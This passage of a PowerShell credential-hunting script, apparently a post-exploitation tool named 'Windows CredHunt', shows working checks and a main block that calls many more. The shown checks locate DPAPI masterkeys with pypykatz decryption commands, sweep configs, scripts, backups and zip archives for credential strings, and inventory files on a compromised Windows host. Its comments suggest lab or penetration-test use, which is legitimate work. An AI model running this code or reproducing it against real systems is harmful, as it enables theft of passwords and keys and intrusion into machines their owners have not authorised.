    Add-Result '12' 'SAM SYSTEM SECURITY Hives' 'LOCATED' ($cmds -join ' ; ') $vault
}

# ==============================================================================
# 13. DPAPI masterkeys / blobs
# ==============================================================================

function Test-DpapiMasterkeys {
    Write-Section "13. DPAPI Masterkeys / Blobs"
    $vault = 'DPAPI Masterkeys and Blobs.md'
    $found = $false
    foreach ($p in Get-ReachableProfiles) {
        $protectDir = Join-Path $p.ProfilePath 'AppData\Roaming\Microsoft\Protect'
        $sidDirs = Get-ChildItem $protectDir -Directory -ErrorAction SilentlyContinue
        foreach ($sd in $sidDirs) {
            $keys = Get-ChildItem $sd.FullName -File -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^[0-9a-fA-F-]{30,}$' }
            foreach ($k in $keys) {
                Write-Found "[$($p.SamAccountName)] DPAPI masterkey: $($k.FullName) (SID: $($sd.PSChildName))"
                Write-Invest "  Offline: pypykatz dpapi masterkey -f `"$($k.FullName)`" -s $($sd.PSChildName) -p <password>"
                Add-Result '13' 'DPAPI Masterkeys' 'LOCATED' "[$($p.SamAccountName)] $($k.FullName) (SID $($sd.PSChildName))" $vault
                $found = $true
            }
        }
    }
    # SYSTEM-context (S-1-5-18) DPAPI master keys live under System32\Microsoft\Protect,
    # NOT under ProgramData/ALLUSERSPROFILE -- see ledger (Task 14 ruling) for the reasoning.
    $systemProtect = "$env:WINDIR\System32\Microsoft\Protect"
    if (Test-Path $systemProtect) {
        $sysSids = Get-ChildItem $systemProtect -Directory -ErrorAction SilentlyContinue
        foreach ($sd in $sysSids) {
            Write-Found "System-context DPAPI masterkey dir: $($sd.FullName)"
            Write-Invest "  Offline: pypykatz dpapi masterkey -f `"$($sd.FullName)`" -s $($sd.PSChildName) --system"
            Add-Result '13' 'DPAPI Masterkeys' 'LOCATED' "$($sd.FullName) (SID $($sd.PSChildName), system context)" $vault
            $found = $true
        }
    }
    if (-not $found) {
        Write-Ok "No DPAPI masterkeys/blobs found"
        Add-Result '13' 'DPAPI Masterkeys' 'SKIPPED' 'none found' ''
    }
}

# ==============================================================================
# 14. Generic config/script/data/backup content sweep
# ==============================================================================

function Get-CredHuntTargetDirs {
    $dirs = [System.Collections.Generic.List[string]]::new()
    $dirs.Add('C:\inetpub\wwwroot')
    $dirs.Add($env:ProgramData)
    $dirs.Add('C:\Program Files')
    $dirs.Add('C:\Program Files (x86)')
    $dirs.Add('C:\Scripts')
    foreach ($p in Get-ReachableProfiles) {
        $dirs.Add((Join-Path $p.ProfilePath 'Desktop'))
        $dirs.Add((Join-Path $p.ProfilePath 'Documents'))
        $dirs.Add((Join-Path $p.ProfilePath 'Downloads'))
    }
    foreach ($d in $script:DiscoveredAppDirs) { $dirs.Add($d) }
    return ($dirs | Where-Object { $_ -and (Test-Path $_) } | Select-Object -Unique)
}

function Test-ZipContents {
    param([string]$ZipPath)
    $hits = [System.Collections.Generic.List[string]]::new()
    try {
        Add-Type -AssemblyName System.IO.Compression.FileSystem -ErrorAction SilentlyContinue
        $zip = [System.IO.Compression.ZipFile]::OpenRead($ZipPath)
        $errCount = 0
        foreach ($entry in $zip.Entries) {
            if ($entry.Length -gt 5MB) { continue }
            try {
                $reader = New-Object System.IO.StreamReader($entry.Open())
                $text = $reader.ReadToEnd()
                $reader.Close()
                if ($text -match $script:CredRe -and $text -notmatch $script:CredNoise) {
                    $hits.Add("$ZipPath!$($entry.FullName)")
                }
            } catch {
                # Most commonly a password-protected entry: OpenRead succeeds (reading
                # the central directory needs no password), but decompressing an
                # encrypted entry's stream throws here. Count it; summarize once below
                # rather than one CmdErr line per entry on an archive with many of them.
                $errCount++
                continue
            }
        }
        $zip.Dispose()
        if ($errCount -gt 0) {
            Write-CmdErr "$ZipPath -- $errCount entr$(if ($errCount -eq 1) { 'y' } else { 'ies' }) could not be read (password-protected or corrupt)"
        }
    } catch {
        Write-CmdErr "Could not read zip $ZipPath -- $($_.Exception.Message)"
    }
    return $hits
}

function Test-ContentSweep {
    Write-Section "14. Config/Script/Data/Backup Content Sweep"
    $vault = 'Content Sweep Credential Matches.md'
    if ($SkipSlow) {
        Write-Ok "SkipSlow set -- content sweep skipped"
        Add-Result '14' 'Content Sweep' 'SKIPPED' 'SkipSlow flag set' ''
        return
    }

    $extensions = @('.config','.conf','.ini','.xml','.yml','.yaml','.env','.json',
                     '.ps1','.psm1','.bat','.vbs','.py',
                     '.sql','.csv','.txt','.log',
                     '.bak','.old')
    $dirs = Get-CredHuntTargetDirs
    $hits = 0

    foreach ($dir in $dirs) {
        $files = Get-ChildItem $dir -Recurse -File -ErrorAction SilentlyContinue |
                 Where-Object { $extensions -contains $_.Extension.ToLower() -and $_.Length -lt 20MB }
        foreach ($f in $files) {
            try {
                $content = Get-Content $f.FullName -Raw -ErrorAction Stop
            } catch {
                Write-CmdErr "Could not read $($f.FullName) -- $($_.Exception.Message)"
                continue
            }
            if ($content -match $script:CredRe -and $content -notmatch $script:CredNoise) {
                $matchedLine = ($content -split "`n" | Where-Object { $_ -match $script:CredRe -and $_ -notmatch $script:CredNoise } | Select-Object -First 1)
                Write-Found "$($f.FullName): $($matchedLine.Trim())"
                Add-Result '14' 'Content Sweep' 'FOUND' "$($f.FullName): $($matchedLine.Trim())" $vault
                $hits++
            }
        }

        $zips = Get-ChildItem $dir -Recurse -File -Filter '*.zip' -ErrorAction SilentlyContinue | Where-Object { $_.Length -lt 50MB }
        foreach ($z in $zips) {
            $zipHits = Test-ZipContents -ZipPath $z.FullName
            foreach ($zh in $zipHits) {
                Write-Found "zip match: $zh"
                Add-Result '14' 'Content Sweep' 'FOUND' "$zh" $vault
                $hits++
            }
        }

        $sevenZips = Get-ChildItem $dir -Recurse -File -Filter '*.7z' -ErrorAction SilentlyContinue
        foreach ($sz in $sevenZips) {
            if (Test-Path $script:SevenZipExe) {
                Write-Invest "7z archive found, 7z.exe companion present but extraction not yet wired: $($sz.FullName)"
                Add-Result '14' 'Content Sweep' 'LOCATED' "$($sz.FullName) (7z.exe present, manual extraction)" $vault
            } else {
                Write-Invest "7z archive found (no 7z.exe companion -- located only): $($sz.FullName)"
                Add-Result '14' 'Content Sweep' 'LOCATED' "$($sz.FullName) (no 7z.exe companion)" $vault
            }
            $hits++
        }
    }

    if ($hits -eq 0) {
        Write-Ok "No credential-shaped content found in the content sweep"
        Add-Result '14' 'Content Sweep' 'SKIPPED' 'none found' ''
    }
}

# ==============================================================================
# 15. Full File Inventory (C:\, filtered) -- catches files/programs planted
#     somewhere other than the targeted dirs checks 9/14 already cover
# ==============================================================================

# Extensions excluded from the inventory: shortcuts, Windows Library pointer files, and
# config/binary noise that shows up by the thousands and is never where a planted file lives.
$script:InventoryExcludedExtensions = @('.lnk', '.ini', '.library-ms', '.dll')

# Operator-staging paths to exclude -- directories WE put there ourselves to run tools
# from, not something a box owner planted. Add more here as needed.
$script:InventoryExcludedPaths = @('C:\temp\win')

function Test-PathExcluded {
    param([string]$Path, [string[]]$ExcludedPrefixes)
    foreach ($prefix in $ExcludedPrefixes) {
        $normalized = $prefix.TrimEnd('\') + '\'
        if ($Path.StartsWith($normalized, [StringComparison]::OrdinalIgnoreCase)) { return $true }
    }
    return $false
}

function Test-FileInventory {
    Write-Section "15. Full File Inventory (C:\, filtered)"
    $vault = 'Full File Inventory.md'
    if ($SkipSlow) {
        Write-Ok "SkipSlow set -- file inventory skipped"
        Add-Result '15' 'File Inventory' 'SKIPPED' 'SkipSlow flag set' ''
        return
    }

    # Top-level dirs only, excluding Windows/Program Files*. Deliberately no -Force below:
    # AppData and ProgramData carry the Hidden attribute by default, and Get-ChildItem
    # -Recurse never descends into a hidden directory without -Force -- so both are pruned
    # from the walk for free, without needing their own exclude list.
    $topDirs = Get-ChildItem -Path 'C:\*' -Directory -Exclude 'Windows', 'Program Files', 'Program Files (x86)' -ErrorAction SilentlyContinue
    $files = $topDirs | Get-ChildItem -Recurse -File -ErrorAction SilentlyContinue |
             Where-Object {
                 ($script:InventoryExcludedExtensions -notcontains $_.Extension.ToLower()) -and
                 -not (Test-PathExcluded -Path $_.FullName -ExcludedPrefixes $script:InventoryExcludedPaths)
             }

    if (-not $files) {
        Write-Ok "No files found in inventory sweep"
        Add-Result '15' 'File Inventory' 'SKIPPED' 'none found' ''
        return
    }

    $rows  = $files | Select-Object FullName, Name, Extension, LastWriteTime
    $count = @($rows).Count

    # Small enough to just read right here -- no need to go open the CSV for a handful of files.
    if ($count -lt 10) {
        foreach ($r in $rows) { Write-Invest $r.FullName }
    }

    if ($NoFileOutput) {
        Write-Invest "$count files found (NoFileOutput set -- inventory CSV not written)"
        Add-Result '15' 'File Inventory' 'LOCATED' "$count files found, CSV not written (NoFileOutput)" ''
        return
    }

    if ($OutFile) {
        $csvDir = Split-Path $OutFile -Parent
        if (-not $csvDir) { $csvDir = '.' }
    } else {
        $csvDir = (Get-Location).Path
    }
    $csvPath = Join-Path $csvDir 'file_inventory.csv'

    try {
        $rows | Export-Csv -Path $csvPath -NoTypeInformation -ErrorAction Stop
        Write-Found "$count files inventoried -> $csvPath"
        Add-Result '15' 'File Inventory' 'LOCATED' "$count files, see $csvPath" $vault
    } catch {
        Write-CmdErr "Could not write inventory CSV: $($_.Exception.Message)"
        Add-Result '15' 'File Inventory' 'CMD_ERROR' "$count files found but CSV write failed: $($_.Exception.Message)" ''
    }
}

# ==============================================================================
# SUMMARY / REPORT
# ==============================================================================

function Show-Summary {
    Write-Host ""
    Write-Host $SEP -ForegroundColor White
    Write-Host "  SUMMARY" -ForegroundColor White
    Write-Host $SEP -ForegroundColor White
    foreach ($status in @('FOUND', 'LOCATED', 'SKIPPED', 'CMD_ERROR')) {
        $rows = $script:Results | Where-Object { $_.Status -eq $status }
        if (-not $rows) { continue }
        $color = switch ($status) { 'FOUND' { 'Red' }; 'LOCATED' { 'Yellow' }; 'SKIPPED' { 'DarkGray' }; default { 'Magenta' } }
        Write-Host ""
        Write-Host "  -- $status ($($rows.Count)) --" -ForegroundColor $color
        foreach ($r in $rows) {
            Write-Host ("  [{0}] {1}: {2}" -f $r.Num, $r.Name, $r.Detail) -ForegroundColor $color
            Write-VaultRef $r.Vault
        }
    }
    Write-Host ""
    Write-Host $SEP -ForegroundColor White
}

function Write-ReportFile {
    if ($NoFileOutput) { return }
    $path = $OutFile
    if (-not $path) { $path = Join-Path (Get-Location).Path 'windows_credhunt_report.txt' }
    try {
        $sb = [System.Text.StringBuilder]::new()
        [void]$sb.AppendLine("Windows CredHunt - Report")
        [void]$sb.AppendLine("Host: $($env:COMPUTERNAME)  User: $($script:WhoamiFull)  IsSystem: $($script:IsSystem)  Date: $(Get-Date)")
        [void]$sb.AppendLine(('=' * 78))
        foreach ($r in $script:Results) {
            if ($r.Status -eq 'SKIPPED') { continue }
            [void]$sb.AppendLine(("{0,-10} {1,-4} {2,-30} {3}" -f $r.Status,$r.Num,$r.Name,$r.Detail))
            if ($r.Vault) { [void]$sb.AppendLine("           -> $($r.Vault)") }
        }
        [System.IO.File]::WriteAllText($path, $sb.ToString(), [System.Text.UTF8Encoding]::new($false))
        Write-Info "Report written: $path"
    } catch {
        Write-CmdErr "Could not write report file: $($_.Exception.Message)"
    }
}

# ==============================================================================
# MAIN
# ==============================================================================

Invoke-Preflight
Show-Banner

Test-GppCpassword
Test-UnattendFiles
Test-SavedSessions
Test-CmdKey
Test-WifiProfiles
Test-AutoLogonCreds
Test-ScheduledTaskCreds
Test-BrowserCredStores
Test-KeePassFiles
Test-HistoryAndMiscArtifacts
Test-GitAndCloudConfigs
Test-SamSystemHives
Test-DpapiMasterkeys
Test-ContentSweep
Test-FileInventory

Show-Summary
Write-ReportFile
